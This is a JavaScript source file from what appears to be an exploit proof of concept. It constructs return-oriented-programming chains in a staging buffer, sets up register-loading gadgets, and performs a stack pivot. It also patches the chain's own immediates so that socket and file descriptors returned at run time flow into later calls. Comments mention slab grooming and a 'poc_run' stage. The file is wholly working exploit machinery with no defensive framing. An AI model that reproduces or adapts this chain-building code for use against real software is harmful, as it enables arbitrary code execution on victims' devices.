//#region Constants
const ROP_H = 0x4000;
// ROP region runs from backing+0x4000 up to just below RESULT_OFF (0xc000). STAGE_READ_TEST (0x8000) is
// BOOT-ONLY (boot.js:332-335 read-test during stage location; never touched in poc_run), and nothing else
// occupies 0x8000..0xc000 at run time, so the chain may safely cross 0x8000. 2026-12-09: raised the ceiling
// 0x3e00->0x7c00 (~15.8KB -> ~31.7KB, ~210 calls) to fit full slab grooming without a child-thread ROP.
const ROP_LIMIT = ROP_H + 0xf800;   // 0x13c00; RESULT_OFF raised to 0x14000 (2026-12-10: ~2x for big exhaust prime)
const PIVOT_BUF = 0x380;
const PIVOT_BUF_ARG = 0x388;
const CHAIN_SENTINEL_LO = 0xdeadbeef;
const CHAIN_SENTINEL_HI = 0xdeadbeef;
//#endregion

//#region Chain
function mount_pivot(stage, targets, c1, cursor) {
  if (ROP_H + cursor > ROP_LIMIT) throw new Error('ROP_TOO_LONG|' + cursor);

  stage_write64(stage_view, PIVOT_BUF, targets.pop_rsp);
  stage_write64(stage_view, PIVOT_BUF_ARG, stage.backing + ROP_H);
  stage_write64(stage_view, STAGE_K + 8, stage.backing + PIVOT_BUF);
  stage_write64(stage_view, STAGE_K + 16, targets.pivot_target);
}

function build_call_sequence(stage, targets, calls, c1, results, restore) {
  const regs = [targets.pop_rdi, targets.pop_rsi, targets.pop_rdx, targets.pop_rcx, targets.pop_r8, targets.pop_r9];

  // fd forwarding: a call tagged {socket:true} stores its return value (rax) into
  // the arg0 (rdi) immediate of every later call tagged {fd:true}, so the fd that
  // socket() returns at run time flows into write()/recvfrom(). There is no
  // memory->register load gadget, so the chain patches its own immediates in place
  // before those calls are reached. Needs a layout pass to know the immediates'
  // offsets up front.
  const dependents = [];
  for (let i = 0; i < calls.length; i++) if (calls[i] && calls[i].fd) dependents.push(i);

  const words_per_call = (call) => {
    let n = 2 + regs.length * 2 + 1; // pop_rax pair + reg pairs + address
    if (results) n += 3; // result store: pop_rdi pair + store_rax
    if (call && call.socket) n += 3 * dependents.length; // one fd store per dependent
    if (call && Array.isArray(call.store_abs)) n += 3 * call.store_abs.length; // store rax to each absolute slot
    if (call && Array.isArray(call.forward)) n += 3 * call.forward.length; // store rax into a named consumer's arg immediate
    return n;
  };
  const starts = new Array(calls.length);
  let acc = 0;
  for (let i = 0; i < calls.length; i++) {
    starts[i] = acc;
    acc += words_per_call(calls[i]) * 8;
  }
  // argN immediate of a call = word index 3 + 2*N (pop_rax,imm, then pop_regN,imm pairs).
  const arg_imm_offset = (index, arg) => starts[index] + (3 + 2 * arg) * 8;
  const fd_imm_offset = (index) => arg_imm_offset(index, 0);

  let cursor = 0;
  const emit = (q) => {
    stage_write64(stage_view, ROP_H + cursor, q);
    cursor += 8;
  };
  const emit_pair = (gadget, value) => {
    emit(gadget);
    emit(value);
  };

  for (let index = 0; index < calls.length; index++) {
    const call = calls[index];
    emit_pair(targets.pop_rax, to_bigint(call.rax === undefined ? 0 : call.rax));
    for (let i = 0; i < regs.length; i++) emit_pair(regs[i], to_bigint(call.args && call.args[i] !== undefined ? call.args[i] : 0));
    emit(to_bigint(call.address));
    if (results) {
      emit_pair(targets.pop_rdi, stage.backing + results + index * 8);
      emit(targets.store_rax);
    }
    if (call && call.socket) {
      for (const dep of dependents) {
        emit_pair(targets.pop_rdi, stage.backing + ROP_H + fd_imm_offset(dep));
        emit(targets.store_rax);
      }
    }
    // store this call's rax (e.g. a forwarded fd) into caller-named absolute
    // addresses, e.g. the rdi-immediate slots of a child thread's ROP chain that
    // the standard {fd:true} forwarding (main-chain only) cannot reach.
    if (call && Array.isArray(call.store_abs)) {
      for (const addr of call.store_abs) {
        emit_pair(targets.pop_rdi, to_bigint(addr));
        emit(targets.store_rax);
      }
    }
    // generalized forwarding: store this call's rax (an fd, an mmap base, ...) into
    // the argN immediate of a later consumer call, named by object reference. Lets a
    // runtime value flow through a multi-stage pipeline (open -> mmap arg4 -> map arg0)
    // that single-fd {socket}/{fd} arg0 forwarding cannot express. Producer must
    // precede the consumer in `calls` so the patch lands before the consumer runs.
    if (call && Array.isArray(call.forward)) {
      for (const f of call.forward) {
        const ti = calls.indexOf(f.to);
        if (ti < 0) throw new Error('FORWARD_TARGET');
        emit_pair(targets.pop_rdi, stage.backing + ROP_H + arg_imm_offset(ti, f.arg | 0));
        emit(targets.store_rax);
      }
    }
  }

  if (restore) {
    emit_pair(targets.pop_rax, to_bigint(restore.value));
    emit_pair(targets.pop_rdi, to_bigint(restore.slot));
    emit(targets.store_rax);
  }
  emit_pair(targets.pop_rsp, c1);
  mount_pivot(stage, targets, c1, cursor);
}

function build_call_chain(stage, targets, address, args, c1, slot, rax, restore = 0) {
  let cursor = 0;
  const emit = (q) => {
    stage_write64(stage_view, ROP_H + cursor, q);
    cursor += 8;
  };
  const emit_pair = (gadget, value) => {
    emit(gadget);
    emit(value);
  };

  emit_pair(targets.pop_rax, to_bigint(rax ?? 0));

  const regs = [targets.pop_rdi, targets.pop_rsi, targets.pop_rdx, targets.pop_rcx, targets.pop_r8, targets.pop_r9];
  for (let i = 0; i < regs.length; i++) emit_pair(regs[i], to_bigint(args[i] ?? 0));

  emit(to_bigint(address));
  emit_pair(targets.pop_rdi, stage.backing + slot);
  emit(targets.store_rax);
  if (restore) {
    emit_pair(targets.pop_rax, to_bigint(restore.value));
    emit_pair(targets.pop_rdi, to_bigint(restore.slot));
    emit(targets.store_rax);
  }
  emit_pair(targets.pop_rsp, c1);
  mount_pivot(stage, targets, c1, cursor);
}
//#endregion

//#region Result slot
function seed_result(offset) {
  stage_write32(stage_view, offset, CHAIN_SENTINEL_LO);
  stage_write32(stage_view, offset + 4, CHAIN_SENTINEL_HI);
}

function result_is_seeded(offset) {
  return stage_view.getUint32(offset, true) === CHAIN_SENTINEL_LO && stage_view.getUint32(offset + 4, true) === CHAIN_SENTINEL_HI;
}
//#endregion
